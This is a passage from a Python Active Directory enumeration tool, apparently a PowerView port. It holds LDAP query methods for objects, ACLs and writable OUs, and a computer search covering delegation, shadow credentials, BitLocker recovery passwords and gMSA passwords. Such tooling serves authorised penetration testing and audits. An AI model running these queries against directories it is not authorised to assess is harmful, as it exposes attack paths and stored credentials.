		ldap_filter = ""
		identity_filter = ""

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw

		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn 
		
		logging.debug(f"[Get-DomainController] Using search base: {searchbase}")

		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			identity_filter = self._build_identity_filter(
				identity_values,
				lambda value: f"(|(name={value})(sAMAccountName={value})(dnsHostName={value}))"
			)

		if args:
			if args.ldapfilter:
				logging.debug(f'[Get-DomainController] Using additional LDAP filter: {args.ldapfilter}')
				ldap_filter += args.ldapfilter

		ldap_filter = f"(&(userAccountControl:1.2.840.113556.1.4.803:=8192){identity_filter}{ldap_filter})"
		logging.debug(f"[Get-DomainController] LDAP search filter: {ldap_filter}")
		entries = []
		entries = self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=properties,
			paged_size = 1000,
			generator=True,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		
		)

		for entry in entries:
			if hasattr(args, 'resolvesids') and args.resolvesids:
				try:
					allowed_to_act = entry["attributes"].get("msDS-AllowedToActOnBehalfOfOtherIdentity", None)
					if allowed_to_act is not None:
						if isinstance(allowed_to_act, list):
							resolved_sids = []
							for sid in allowed_to_act:
								resolved_sids.append(self.convertfrom_sid(sid))
							entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = resolved_sids
						else:
							entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = self.convertfrom_sid(allowed_to_act)
				except Exception as e:
					logging.debug(f"[Get-DomainController] Error resolving sids: {str(e)}")

		return entries

	def get_domainobject(self, args=None, properties=None, identity=None, identity_filter=None, ldap_filter=None, searchbase=None, sd_flag=None, include_deleted=False, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, size_limit=0):
		def_prop = [
			ldap3.ALL_ATTRIBUTES
		]
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		include_deleted = (args.include_deleted if hasattr(args, 'include_deleted') and args.include_deleted else include_deleted) or bool(getattr(args, 'deleted', False))
		properties = set(properties or def_prop)
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw

		controls = []
		if sd_flag:
			controls.extend(security_descriptor_control(sdflags=sd_flag))

		if include_deleted:
			controls.append(show_deleted_control(criticality=True))

		identity_filter = "" if not identity_filter else identity_filter
		ldap_filter = "" if not ldap_filter else ldap_filter
		identity_values = self._resolve_identity_values(identity, args)
		if identity_values and not identity_filter:
			def build_identity_filter(value):
				if is_dn(value):
					return f"(distinguishedName={value})"
				if is_sid(value):
					return f"(objectSid={value})"
				return f"(|(samAccountName={value})(name={value})(displayName={value})(objectSid={value})(distinguishedName={value})(dnsHostName={value})(objectGUID=*{value}*))"
			identity_filter = self._build_identity_filter(identity_values, build_identity_filter)
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn

		logging.debug(f"[Get-DomainObject] Using search base: {searchbase}")
		if args:
			if hasattr(args, 'ldapfilter') and args.ldapfilter:
				logging.debug(f'[Get-DomainObject] Using additional LDAP filter from args: {args.ldapfilter}')
				ldap_filter += f"{args.ldapfilter}"
			
			if hasattr(args, 'deleted') and args.deleted:
				logging.debug(f'[Get-DomainObject] Using deleted flag from args: {args.deleted}')
				ldap_filter += f"(isDeleted=*)"

		ldap_filter = f'(&(objectClass=*){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainObject] LDAP search filter: {ldap_filter}')
		entries = self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=list(properties),
			size_limit=size_limit,
			paged_size = 1000,
			generator=True,
			controls=controls,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		return entries

	def restore_domainobject(self, identity=None, new_name=None, targetpath=None, args=None):
		new_name = args.new_name if hasattr(args, 'new_name') and args.new_name else new_name
		targetpath = args.targetpath if hasattr(args, 'targetpath') and args.targetpath else targetpath
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.restore_domainobject(identity=ident, new_name=new_name, targetpath=targetpath, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		searchbase = f"CN=Deleted Objects,{self.root_dn}"

		logging.debug(f"[Restore-DomainObject] Searching for {identity} in deleted objects container")
		entries = self.get_domainobject(
			identity=identity,
			searchbase=searchbase,
			include_deleted=True
		)
		if len(entries) == 0:
			logging.error(f"[Restore-DomainObject] {identity} not found in domain")
			return False
		elif len(entries) > 1:
			logging.error(f"[Restore-DomainObject] More than one object found. Use objectSid instead.")
			return False

		entry = entries[0]
		entry_attributes = entry.get('attributes', {})
		entry_dn = entry_attributes.get('distinguishedName')
		entry_san = entry_attributes.get('sAMAccountName')
		entry_name = entry_attributes.get('name')
		entry_rdn = entry_attributes.get('msDS-LastKnownRDN')
		entry_last_parent = entry_attributes.get('lastKnownParent')
		entry_classes = entry_attributes.get('objectClass') or []
		if isinstance(entry_classes, str):
			entry_classes = [entry_classes]

		if not entry_dn:
			logging.error(f"[Restore-DomainObject] Object has no distinguishedName")
			return False

		basedn = entry_last_parent if entry_last_parent else self.root_dn
		if targetpath:
			basedn = targetpath

		rdn_prefix = "OU" if any(str(cls).casefold() == "organizationalunit" for cls in entry_classes) else "CN"
		if entry_rdn:
			rdn_value = entry_rdn
		elif entry_san:
			rdn_value = entry_san
		elif entry_name:
			rdn_value = entry_name.split('\nDEL:', 1)[0]
		else:
			first_rdn = entry_dn.split(',', 1)[0]
			rdn_value = first_rdn.split('=', 1)[1].split('\nDEL:', 1)[0] if '=' in first_rdn else 'UnknownObject'
		new_dn = f"{rdn_prefix}={escape_rdn(rdn_value)},{basedn}"

		logging.debug(f"[Restore-DomainObject] Found {entry_dn} in deleted objects container")
		logging.warning(f"[Restore-DomainObject] Recovering object from deleted objects container into {new_dn}")
		
		obj = {
			'isDeleted': [
				(ldap3.MODIFY_DELETE, [])
			],
			'distinguishedName': [
				(ldap3.MODIFY_REPLACE, [new_dn])
			]
		}

		if new_name:
			if entry_san and entry_san.lower() != new_name.lower():
				obj['sAMAccountName'] = [
					(ldap3.MODIFY_REPLACE, [new_name])
				]

		succeeded = self.ldap_session.modify(
			entry_dn, 
			obj,
			controls=[
				show_deleted_control(criticality=True),
				extended_dn_control(criticality=True)
			]
		)
		if not succeeded:
			logging.error(f"[Restore-DomainObject] Failed to restore {entry_san}")
			return False
		else:
			logging.info(f'[Restore-DomainObject] Success! {entry_san} restored')
			return True

	def remove_domainobject(self, identity, searchbase=None, args=None, search_scope=ldap3.SUBTREE):
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn

		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domainobject(ident, searchbase=searchbase, args=args, search_scope=search_scope))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		targetobject = self.get_domainobject(identity=identity, properties=[
			'sAMAccountname',
			'ObjectSID',
			'distinguishedName',
		], searchbase=searchbase, search_scope=search_scope)
		
		# verify if the identity exists
		if len(targetobject) > 1:
			logging.error(f"[Remove-DomainObject] More than one object found")
			return False
		elif len(targetobject) == 0:
			logging.error(f"[Remove-DomainObject] {identity} not found in domain")
			return False

		if isinstance(targetobject, list):
			targetobject_dn = targetobject[0]["attributes"]["distinguishedName"]
		else:
			targetobject_dn = targetobject["attributes"]["distinguishedName"]

		logging.debug(f"[Remove-DomainObject] Found {targetobject_dn} in domain")
		logging.warning(f"[Remove-DomainObject] Removing object from domain")
		
		succeeded = self.ldap_session.delete(targetobject_dn)

		if not succeeded:
			logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Remove-DomainObject] Failed to modify, view debug message with --debug")
		else:
			logging.info(f'[Remove-DomainObject] Success! {targetobject_dn} removed')

		return succeeded

	def get_domainobjectowner(self, identity=None, ldapfilter=None, searchbase=None, args=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		ObjectOwner = _lazy('ObjectOwner')
		ldapfilter = args.ldapfilter if hasattr(args, 'ldapfilter') and args.ldapfilter else ldapfilter
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		if not searchbase:
			searchbase = self.root_dn
		
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		objects = self.get_domainobject(
			identity=identity,
			properties=[
				'cn',
				'nTSecurityDescriptor',
				'sAMAccountname',
				'objectSid',
				'distinguishedName',
			],
			searchbase=searchbase,
			ldap_filter=ldapfilter,
			sd_flag=0x01,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		sid_cache = {}
		for i in range(len(objects)):
			sd = objects[i].get('attributes', {}).get('nTSecurityDescriptor', None)
			if not sd:
				continue
			parser = ObjectOwner(objects[i])
			owner_sid = parser.read()
			if not owner_sid:
				continue
			if owner_sid not in sid_cache:
				sid_cache[owner_sid] = self.convertfrom_sid(owner_sid)
			ownersid = "%s (%s)" % (sid_cache[owner_sid], owner_sid)
			objects[i] = modify_entry(
				objects[i],
				new_attributes = {
					"Owner": ownersid
				},
				remove = [
					'nTSecurityDescriptor'
				]
			)

		return objects

	def get_domainou(self, args=None, properties=None, identity=None, searchbase=None, resolve_gplink=False, search_scope=ldap3.SUBTREE, sd_flag=None, writable=False, no_cache=False, no_vuln_check=False, raw=False):
		AccessControl = _lazy('AccessControl')
		def_prop = [
			'objectClass',
			'ou',
			'distinguishedName',
			'instanceType',
			'whenCreated',
			'whenChanged',
			'uSNCreated',
			'uSNChanged',
			'name',
			'objectGUID',
			'objectCategory',
			'gPLink',
			'dSCorePropagationData'
		]
		writable = args.writable if hasattr(args, 'writable') and args.writable else writable
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		properties = set(properties or def_prop)
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		resolve_gplink = args.resolve_gplink if hasattr(args, 'resolve_gplink') and args.resolve_gplink else resolve_gplink
		ldap_filter = ""
		identity_filter = "" 

		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			identity_filter = self._build_identity_filter(
				identity_values,
				lambda value: f"(|(name={value})(distinguishedName={value}))"
			)

		if writable:
			exclude_list = [
				"S-1-5-32-544",
				"S-1-5-18",
				"S-1-5-32-548",
				"S-1-5-32-550",
			]
			exclude_rids = [
				"-512",
				"-519",
				"-520",
				"-521",
			]
			relevant_rights = {
				"CreateChild": 0x00000001,
				"GenericAll": 0x10000000,
				"WriteDACL": 0x00040000,
				"WriteOwner": 0x00080000
			}
			relevant_object_types = {
				"00000000-0000-0000-0000-000000000000": "All Objects",
				"0feb936f-47b3-49f2-9386-1dedc2c23765": "msDS-DelegatedManagedServiceAccount",
			}

			properties.add('ntSecurityDescriptor')
			sd_flag = 0x07

			username = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami
			entries = self.get_domainobject(ldap_filter=f"(sAMAccountName={escape_filter_chars(username)})", properties=['objectSid', 'memberOf'])
			if len(entries) == 0:
				logging.error(f"[Get-DomainOU] Current user {username} not found")
				return []
			elif len(entries) > 1:
				logging.error(f"[Get-DomainOU] More than one current user {username} found")
				return []

			current_user_sid = entries[0].get("attributes", {}).get("objectSid")
			if current_user_sid:
				if current_user_sid in exclude_list:
					exclude_list.remove(current_user_sid)
				current_user_rid = f"-{current_user_sid.split('-')[-1]}"
				if current_user_rid in exclude_rids:
					exclude_rids.remove(current_user_rid)

			member_of = entries[0].get("attributes", {}).get("memberOf", [])
			if isinstance(member_of, str):
				member_of = [member_of]
			
			for group in member_of:
				group_entries = self.get_domainobject(ldap_filter=f"(distinguishedName={escape_filter_chars(group)})", properties=['objectSid'])
				for group_entry in group_entries:
					group_sid = group_entry.get("attributes", {}).get("objectSid")
					if not group_sid:
						continue
					if group_sid in exclude_list:
						exclude_list.remove(group_sid)
					group_rid = f"-{group_sid.split('-')[-1]}"
					if group_rid in exclude_rids:
						exclude_rids.remove(group_rid)

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw

		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		
		gplink = getattr(args, 'gplink', None)
		extra_filter = getattr(args, 'ldapfilter', None)
		if gplink:
			ldap_filter += f"(gplink=*{gplink}*)"
		if extra_filter:
			logging.debug(f'[Get-DomainOU] Using additional LDAP filter: {extra_filter}')
			ldap_filter += f"{extra_filter}"

		ldap_filter = f'(&(objectCategory=organizationalUnit){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainOU] LDAP search filter: {ldap_filter}')
		
		controls = security_descriptor_control(sdflags=sd_flag) if sd_flag is not None else None
		
		entries = self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=list(properties),
			paged_size = 1000,
			generator=True,
			search_scope=search_scope,
			controls=controls,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		gpo_map = {}
		if resolve_gplink and entries:
			all_gpos = self.get_domaingpo(properties=["cn", "name", "displayName"], no_cache=no_cache, no_vuln_check=True) or []
			for gpo in all_gpos:
				gattrs = gpo.get("attributes", {})
				gname = gattrs.get("name") or gattrs.get("cn")
				gdisplay = gattrs.get("displayName")
				if isinstance(gname, list) and gname:
					gname = gname[0]
				if isinstance(gdisplay, list) and gdisplay:
					gdisplay = gdisplay[0]
				if gname and gdisplay:
					gpo_map[str(gname).casefold()] = gdisplay

		writable_entries = []
		for entry in entries:
			is_writable = False
			if writable:
				logging.debug(f"[Get-DomainOU] Checking if {entry.get('attributes', {}).get('distinguishedName', None)} is writable")
				if 'nTSecurityDescriptor' not in list(entry['attributes'].keys()):
					continue

				sd_data = entry.get('attributes', {}).get('nTSecurityDescriptor', None)
				if not sd_data:
					continue

				sd_parser = AccessControl.parse_sd(sd_data, raw=True)
				for ace in sd_parser['Dacl']:
					if ace.get('type') not in ('ACCESS_ALLOWED_ACE', 'ACCESS_ALLOWED_OBJECT_ACE'):
						continue
					trustee = ace['trustee']
					permissions = ace['permissions']
					if trustee in exclude_list:
						continue
					skip_trustee = False
					for rid in exclude_rids:
						if trustee.endswith(rid):
							skip_trustee = True
							break
					if skip_trustee:
						continue
					has_relevant_right = any(permissions & right_value for right_value in relevant_rights.values())
					if not has_relevant_right:
						continue
					is_writable = True
					break

				if "attributes" in entry:
					entry["attributes"].pop("nTSecurityDescriptor", None)

			if resolve_gplink:
				gplink_raw = entry.get('attributes', {}).get('gPLink')
				if isinstance(gplink_raw, list):
					gplink_raw = ''.join(str(x) for x in gplink_raw)
				if gplink_raw:
					gplinks = re.findall(r"(\{{0,1}([0-9a-fA-F]){8}-([0-9a-fA-F]){4}-([0-9a-fA-F]){4}-([0-9a-fA-F]){4}-([0-9a-fA-F]){12}\}{0,1})", str(gplink_raw), re.M)
					if gplinks:
						gplink_list = []
						for guid in [guids[0] for guids in gplinks]:
							gpo_display = gpo_map.get(guid.casefold())
							if gpo_display:
								gplink_list.append("{} ({})".format(guid, gpo_display))
							else:
								logging.debug("[Get-DomainOU] gPLink not found. Cant resolve %s" % (guid))
						if gplink_list:
							entry["attributes"]["gPLink"] = gplink_list

			if writable:
				if is_writable:
					writable_entries.append(entry)
			else:
				writable_entries.append(entry)

		return writable_entries

	def get_domainobjectacl(self, identity=None, security_identifier=None, ldapfilter=None, resolveguids=False, guids_map_dict=None, searchbase=None, args=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, depth=0, include_ace_identity=False, *, interesting_only=False, rights_filter=None, include_broad_trustees=False, include_deleted=False):
		ACLEnum = _lazy('ACLEnum')
		include_ace_identity = include_ace_identity or bool(getattr(args, 'include_ace_identity', False))
		if args:
			if getattr(args, 'security_identifier', None):
				security_identifier = args.security_identifier
			if getattr(args, 'depth', None):
				depth = args.depth
			if getattr(args, 'searchbase', None):
				searchbase = args.searchbase
			if getattr(args, 'ldapfilter', None):
				ldapfilter = args.ldapfilter
			if getattr(args, 'resolveguids', False):
				resolveguids = args.resolveguids
			if getattr(args, 'no_cache', False):
				no_cache = args.no_cache
			if getattr(args, 'no_vuln_check', False):
				no_vuln_check = args.no_vuln_check
			if getattr(args, 'raw', False):
				raw = args.raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity
			
		searchbase = searchbase or self.root_dn
		ldapfilter = f"(&{ldapfilter}(nTSecurityDescriptor=*))" if ldapfilter else "(nTSecurityDescriptor=*)"

		guids_dict = guids_map_dict or {}
		if not guids_map_dict:
			try:
				logging.debug(f"[Get-DomainObjectAcl] Searching for GUIDs in CN=Extended-Rights,{self.configuration_dn}")
				entries = self.ldap_session.extend.standard.paged_search(
					f"CN=Extended-Rights,{self.configuration_dn}", 
					"(rightsGuid=*)", 
					attributes=['displayName', 'rightsGuid'], 
					paged_size=1000, 
					generator=True, 
					search_scope=ldap3.SUBTREE, 
					no_cache=no_cache, 
					no_vuln_check=True,
					raw=True
				)
				for entry in entries:
					rights_guid = entry['attributes'].get('rightsGuid')
					display_name = entry['attributes'].get('displayName')

					if isinstance(rights_guid, list) and rights_guid:
						rights_guid = rights_guid[0]
					if isinstance(display_name, list) and display_name:
						display_name = display_name[0]

					if rights_guid and display_name:
						guids_dict[rights_guid] = display_name
			except ldap3.core.exceptions.LDAPOperationResult:
				logging.error(f"[Get-DomainObjectAcl] Error searching for GUIDs in CN=Extended-Rights,{self.configuration_dn}. Ignoring...")

		principal_SID = None
		if security_identifier and not is_sid(security_identifier):
			principalsid_entry = self.get_domainobject(
				identity=security_identifier, 
				properties=['objectSid', 'memberOf'], 
				no_cache=no_cache, 
				searchbase=self.root_dn, 
				no_vuln_check=no_vuln_check
			)
			
			if len(principalsid_entry) == 0:
				logging.debug('[Get-DomainObjectAcl] Principal not found. Searching in Well Known SIDs...')
				principal_SID = resolve_WellKnownSID(security_identifier)

				if principal_SID:
					principal_SID = principal_SID.get("objectSid")
					logging.debug(f"[Get-DomainObjectAcl] Found in well known SID: {principal_SID}")
				else:
					raise ValueError(f'[Get-DomainObjectAcl] Principal {security_identifier} not found. Try to use DN')
			elif len(principalsid_entry) > 1:
				raise ValueError(f'[Get-DomainObjectAcl] Principal {security_identifier} matches multiple objects. Use exact match')

			security_identifier = principalsid_entry[0].get('attributes', {}).get('objectSid') if not principal_SID else principal_SID
		
		principalidentity_map = None
		if security_identifier and depth > 0:
			principalidentity_map = {}
			start_display = self.convertfrom_sid(security_identifier, no_cache=no_cache)
			start_entry = self.get_domainobject(
				identity=security_identifier,
				properties=['objectSid', 'memberOf', 'sAMAccountName', 'cn'],
				no_cache=no_cache,
				searchbase=self.root_dn,
				no_vuln_check=no_vuln_check
			)
			start_attrs = start_entry[0].get('attributes', {}) if start_entry else {}
			start_sid = start_attrs.get('objectSid') or security_identifier
			if isinstance(start_sid, list) and start_sid:
				start_sid = start_sid[0]
			principalidentity_map[start_sid] = {'display': start_display, 'via': None}
			memberof_queue = []
			mo = start_attrs.get('memberOf') or []
			if isinstance(mo, str):
				mo = [mo]
			for dn in mo:
				memberof_queue.append((dn, start_display))
			visited = set()
			level = 0
			while level < depth and memberof_queue:
				next_queue = []
				for dn, chain in memberof_queue:
					if dn in visited:
						continue
					visited.add(dn)
					group_entry = self.get_domainobject(
						identity=escape_filter_chars(dn),
						properties=['objectSid', 'memberOf', 'sAMAccountName', 'cn'],
						no_cache=no_cache,
						searchbase=self.root_dn,
						no_vuln_check=no_vuln_check
					)
					if not group_entry:
						continue
					gattrs = group_entry[0].get('attributes', {})
					gsid = gattrs.get('objectSid')
					if isinstance(gsid, list) and gsid:
						gsid = gsid[0]
					gname = gattrs.get('sAMAccountName') or gattrs.get('cn')
					if isinstance(gname, list) and gname:
						gname = gname[0]
					if gsid and gname:
						new_chain = f"({gname}) -> {chain}"
						principalidentity_map[gsid] = {'display': new_chain, 'via': gname}
						mo2 = gattrs.get('memberOf') or []
						if isinstance(mo2, str):
							mo2 = [mo2]
						for dn2 in mo2:
							next_queue.append((dn2, new_chain))
				memberof_queue = next_queue
				level += 1

		target_dn = None
		if identity:
			identity_entries = self.get_domainobject(
				identity=identity, 
				properties=['objectSid', 'distinguishedName'], 
				searchbase=searchbase, 
				no_cache=no_cache, 
				no_vuln_check=no_vuln_check
			)
			
			if len(identity_entries) == 0:
				raise ValueError(f'[Get-DomainObjectAcl] Identity {identity} not found. Try to use DN')
			elif len(identity_entries) > 1:
				raise ValueError(f'[Get-DomainObjectAcl] Identity {identity} matches multiple objects. Use exact match')
			
			target_dn = identity_entries[0].get("attributes", {}).get("distinguishedName")
			if isinstance(target_dn, list):
				target_dn = "".join(target_dn)
				
			logging.debug(f'[Get-DomainObjectAcl] Target identity found in domain {target_dn}')
			identity = target_dn
			logging.debug(f"[Get-DomainObjectAcl] Searching for identity {identity}")
		else:
			logging.warning('[Get-DomainObjectAcl] Recursing all domain objects. This might take a while')
			
		entries = self.get_domainobject(
			identity=identity if identity else "", 
			properties=['nTSecurityDescriptor', 'sAMAccountName', 'distinguishedName', 'objectSid', 'objectClass'],
			searchbase=searchbase, 
			ldap_filter=ldapfilter,
			sd_flag=0x05,
			search_scope=search_scope,
			include_deleted=include_deleted,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		if not entries:
			raise ValueError('[Get-DomainObjectAcl] No readable security descriptors found in scope')

		enum = ACLEnum(
			self,
			entries,
			searchbase,
			resolveguids=resolveguids,
			targetidentity=identity,
			principalidentity=(principalidentity_map if principalidentity_map else security_identifier),
			guids_map_dict=guids_dict,
			no_cache=no_cache,
			include_ace_identity=include_ace_identity,
			interesting_only=interesting_only,
			rights_filter=rights_filter,
			include_broad_trustees=include_broad_trustees
		)
		return enum.read_dacl()

	def find_interestingdomainacl(self, ldapfilter=None, searchbase=None, rights_filter=None, include_broad_trustees=False, resolveguids=True, tombstone=False, args=None, no_cache=False, no_vuln_check=False, raw=False):
		if args:
			ldapfilter = args.ldapfilter if hasattr(args, 'ldapfilter') and args.ldapfilter else ldapfilter
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
			rights_filter = args.rights_filter if hasattr(args, 'rights_filter') and args.rights_filter else rights_filter
			include_broad_trustees = args.include_broad_trustees if hasattr(args, 'include_broad_trustees') else include_broad_trustees
			resolveguids = args.resolveguids if hasattr(args, 'resolveguids') and args.resolveguids else resolveguids
			tombstone = args.tombstone if hasattr(args, 'tombstone') and args.tombstone else tombstone
			no_cache = args.no_cache if hasattr(args, 'no_cache') else no_cache
			no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') else no_vuln_check
			raw = args.raw if hasattr(args, 'raw') else raw

		if rights_filter:
			logging.debug(f"[Find-InterestingDomainAcl] Restricting to rights filter {rights_filter}")

		return self.get_domainobjectacl(
			ldapfilter=ldapfilter,
			searchbase=searchbase,
			resolveguids=resolveguids,
			interesting_only=True,
			rights_filter=rights_filter,
			include_broad_trustees=include_broad_trustees,
			include_deleted=tombstone,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

	def get_domaincomputer(self, args=None, properties=None, identity=None, searchbase=None, resolvesids=False, ldapfilter=None, include_ip=False, include_laps=False, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		RBCD = _lazy('RBCD')
		def_prop = [
			'objectClass',
			'lastLogonTimestamp',
			'objectCategory',
			'servicePrincipalName',
			'dNSHostName',
			'sAMAccountType',
			'sAMAccountName',
			'logonCount',
			'objectSid',
			'primaryGroupID',
			'pwdLastSet',
			'lastLogon',
			'lastLogoff',
			'badPasswordTime',
			'badPwdCount',
			'userAccountControl',
			'objectGUID',
			'name',
			'instanceType',
			'distinguishedName',
			'cn',
			'operatingSystem',
			'msDS-SupportedEncryptionTypes',
			'description'
		]
		if args and hasattr(args, 'properties') and args.properties:
			properties = set(args.properties)
		else:
			properties = set(properties or def_prop)

		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		if not searchbase:
			searchbase = self.root_dn
		ldapfilter = args.ldapfilter if hasattr(args, 'ldapfilter') and args.ldapfilter else ldapfilter
		include_ip = args.include_ip if hasattr(args, 'include_ip') and args.include_ip else include_ip
		resolvesids = args.resolvesids if hasattr(args, 'resolvesids') and args.resolvesids else resolvesids
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		logging.debug(f"[Get-DomainComputer] Using search base: {searchbase}")
		
		ldap_filter = ""
		identity_filter = ""

		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			def build_identity_filter(value):
				if is_dn(value):
					return f"(distinguishedName={value})"
				if is_sid(value):
					return f"(objectSid={value})"
				return f"(|(name={value})(sAMAccountName={value})(dnsHostName={value})(cn={value}))"
			identity_filter = self._build_identity_filter(identity_values, build_identity_filter)

		if args:
			if hasattr(args, 'unconstrained') and args.unconstrained:
				logging.debug("[Get-DomainComputer] Searching for computers with unconstrained delegation")
				ldap_filter += '(userAccountControl:1.2.840.113556.1.4.803:=524288)'
			if hasattr(args, 'enabled') and args.enabled:
				logging.debug("[Get-DomainComputer] Searching for enabled computer")
				ldap_filter += '(!(userAccountControl:1.2.840.113556.1.4.803:=2))'
			if hasattr(args, 'disabled') and args.disabled:
				logging.debug("[Get-DomainComputer] Searching for disabled computer")
				ldap_filter += '(userAccountControl:1.2.840.113556.1.4.803:=2)'
			if hasattr(args, 'wks') and args.wks:
				logging.debug("[Get-DomainComputer] Searching for workstations")
				ldap_filter += '(&(operatingSystem=*)(!(operatingSystem=*Server*)))'
			if hasattr(args, 'srvs') and args.srvs:
				logging.debug("[Get-DomainComputer] Searching for servers")
				ldap_filter += '(&(operatingSystem=*)(operatingSystem=*Server*))'
			if hasattr(args, 'obsolete') and args.obsolete:
				logging.debug("[Get-DomainComputer] Searching for obsolete computer")
				obsolete_os_patterns = ['2000', 'Windows XP', 'Windows Server 2003', 'Windows Server 2008', 'Windows 7', 'Windows 8', 'Windows Server 2012']
				os_filter = '(|' + ''.join(f'(operatingSystem=*{pat}*)' for pat in obsolete_os_patterns) + ')'
				ldap_filter += os_filter
				properties.add('operatingSystem')
				properties.add('operatingSystemVersion')
			if hasattr(args, 'trustedtoauth') and args.trustedtoauth:
				logging.debug("[Get-DomainComputer] Searching for computers that are trusted to authenticate for other principals")
				ldap_filter += '(msds-allowedtodelegateto=*)'
				properties.add('msds-AllowedToDelegateTo')

			if hasattr(args, 'rbcd') and args.rbcd:
				logging.debug("[Get-DomainComputer] Searching for computers that are configured to allow resource-based constrained delegation")
				ldap_filter += '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)'
				properties.add('msDS-AllowedToActOnBehalfOfOtherIdentity')
			if hasattr(args, 'shadowcred') and args.shadowcred:
				logging.debug("[Get-DomainComputer] Searching for computers that are configured to have msDS-KeyCredentialLink attribute set")
				ldap_filter += '(msDS-KeyCredentialLink=*)'
				properties.add('msDS-KeyCredentialLink')
			if hasattr(args, 'printers') and args.printers:
				logging.debug("[Get-DomainComputer] Searching for printers")
				ldap_filter += '(objectCategory=printQueue)'
			if hasattr(args, 'spn') and args.spn:
				logging.debug(f"[Get-DomainComputer] Searching for computers with SPN attribute: {args.spn}")
				ldap_filter += '(servicePrincipalName=*)'
			if hasattr(args, 'excludedcs') and args.excludedcs:
				logging.debug("[Get-DomainComputer] Excluding domain controllers")
				ldap_filter += '(!(userAccountControl:1.2.840.113556.1.4.803:=8192))'
			if hasattr(args, 'bitlocker') and args.bitlocker:
				logging.debug("[Get-DomainComputer] Searching for computers with BitLocker keys")
				ldap_filter += '(objectClass=msFVE-RecoveryInformation)'
				properties.add('msFVE-KeyPackage')
				properties.add('msFVE-RecoveryGuid')
				properties.add('msFVE-RecoveryPassword')
				properties.add('msFVE-VolumeGuid')
			if hasattr(args, 'gmsapassword') and args.gmsapassword:
				logging.debug("[Get-DomainComputer] Searching for computers with GSMA password stored")
				ldap_filter += '(objectClass=msDS-GroupManagedServiceAccount)'
				properties.add('msDS-ManagedPassword')
				properties.add('msDS-GroupMSAMembership')
				properties.add('msDS-ManagedPasswordInterval')
				properties.add('msDS-ManagedPasswordId')
			if hasattr(args, 'pre2k') and args.pre2k:
				logging.debug("[Get-DomainComputer] Search for Pre-Created Windows 2000 computer")
				ldap_filter += '(userAccountControl=4128)(logonCount=0)'

		if ldapfilter:
			logging.debug(f'[Get-DomainComputer] Using additional LDAP filter: {ldapfilter}')
			ldap_filter += f"{ldapfilter}"

		laps_filter = bool(getattr(args, 'laps', False))
